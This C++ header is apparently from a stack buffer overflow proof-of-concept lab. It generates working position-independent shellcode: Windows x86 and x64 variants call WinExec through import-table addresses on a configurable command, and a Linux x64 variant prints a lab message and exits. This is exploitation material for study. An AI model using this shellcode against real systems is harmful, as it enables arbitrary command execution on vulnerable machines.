#ifndef STACK_BOF_POC_LAB_SHELLCODE_HPP
#define STACK_BOF_POC_LAB_SHELLCODE_HPP

#include "binfmt.hpp"
#include "lab_config.h"

#include <cstdint>
#include <string>

namespace lab {

struct Shellcode {
    Bytes bytes;
    std::size_t cmdOffset = 0;
    std::size_t deltaField = 0;
    std::size_t winExecField = 0;
    std::size_t exitField = 0;
};

inline void put32(Bytes &b, std::size_t off, std::uint32_t value) {
    for (unsigned i = 0; i < 4; ++i)
        b[off + i] = static_cast<std::uint8_t>(value >> (8 * i));
}

inline void put64(Bytes &b, std::size_t off, std::uint64_t value) {
    for (unsigned i = 0; i < 8; ++i)
        b[off + i] = static_cast<std::uint8_t>(value >> (8 * i));
}

inline void push8(Bytes &b, std::uint8_t v) { b.push_back(v); }

inline void push32(Bytes &b, std::uint32_t v) {
    for (unsigned i = 0; i < 4; ++i)
        b.push_back(static_cast<std::uint8_t>(v >> (8 * i)));
}

inline void push64(Bytes &b, std::uint64_t v) {
    for (unsigned i = 0; i < 8; ++i)
        b.push_back(static_cast<std::uint8_t>(v >> (8 * i)));
}

inline void pushBytes(Bytes &b, std::initializer_list<std::uint8_t> values) {
    for (std::uint8_t v : values) b.push_back(v);
}

inline void pushString(Bytes &b, const std::string &s, bool terminator) {
    for (char c : s) b.push_back(static_cast<std::uint8_t>(c));
    if (terminator) b.push_back(0);
}

inline Shellcode windowsX86(std::uint32_t winExecIat, std::uint32_t exitIat) {
    Shellcode sc;
    Bytes &b = sc.bytes;

    pushBytes(b, {0xe8, 0x00, 0x00, 0x00, 0x00});
    const std::size_t next = b.size();
    push8(b, 0x58);
    push8(b, 0x05);
    sc.deltaField = b.size();
    push32(b, 0);
    push8(b, 0x6a); push8(b, LAB_SHOW_CMD);
    push8(b, 0x50);
    sc.winExecField = b.size();
    pushBytes(b, {0xff, 0x15});
    push32(b, 0);
    push8(b, 0x6a); push8(b, LAB_EXIT_CODE);
    sc.exitField = b.size();
    pushBytes(b, {0xff, 0x15});
    push32(b, 0);
    sc.cmdOffset = b.size();
    pushString(b, LAB_COMMAND, true);

    put32(b, sc.deltaField, static_cast<std::uint32_t>(sc.cmdOffset - next));
    put32(b, sc.winExecField + 2, winExecIat);
    put32(b, sc.exitField + 2, exitIat);
    return sc;
}

inline Shellcode windowsX64(std::uint64_t winExecIat, std::uint64_t exitIat) {
    Shellcode sc;
    Bytes &b = sc.bytes;

    pushBytes(b, {0xe8, 0x00, 0x00, 0x00, 0x00});
    const std::size_t next = b.size();
    push8(b, 0x58);
    sc.deltaField = b.size();
    pushBytes(b, {0x48, 0x05});
    push32(b, 0);
    pushBytes(b, {0x48, 0x89, 0xc1});
    push8(b, 0xba); push32(b, LAB_SHOW_CMD);
    pushBytes(b, {0x48, 0x83, 0xe4, 0xf0});
    pushBytes(b, {0x48, 0x83, 0xec, 0x20});
    sc.winExecField = b.size();
    pushBytes(b, {0x48, 0xb8});
    push64(b, 0);
    pushBytes(b, {0xff, 0x10});
    push8(b, 0xb9); push32(b, LAB_EXIT_CODE);
    sc.exitField = b.size();
    pushBytes(b, {0x48, 0xb8});
    push64(b, 0);
    pushBytes(b, {0xff, 0x10});
    sc.cmdOffset = b.size();
    pushString(b, LAB_COMMAND, true);

    put32(b, sc.deltaField + 2, static_cast<std::uint32_t>(sc.cmdOffset - next));
    put64(b, sc.winExecField + 2, winExecIat);
    put64(b, sc.exitField + 2, exitIat);
    return sc;
}

inline Shellcode linuxX64() {
    const std::string message = LAB_NATIVE_MESSAGE;
    Shellcode sc;
    Bytes &b = sc.bytes;

    pushBytes(b, {0x48, 0x83, 0xe4, 0xf0});
    push8(b, 0xb8); push32(b, 1);
    push8(b, 0xbf); push32(b, 1);
    pushBytes(b, {0x48, 0x8d, 0x35});
    sc.deltaField = b.size();
    push32(b, 0);
    const std::size_t afterLea = b.size();
    push8(b, 0xba); push32(b, static_cast<std::uint32_t>(message.size()));
    pushBytes(b, {0x0f, 0x05});
    push8(b, 0xbf); push32(b, LAB_EXIT_CODE);
    push8(b, 0xb8); push32(b, 60);
    pushBytes(b, {0x0f, 0x05});
    sc.cmdOffset = b.size();
    sc.winExecField = sc.cmdOffset;
    pushString(b, message, false);

    put32(b, sc.deltaField, static_cast<std::uint32_t>(sc.cmdOffset - afterLea));
    return sc;
}

}

#endif
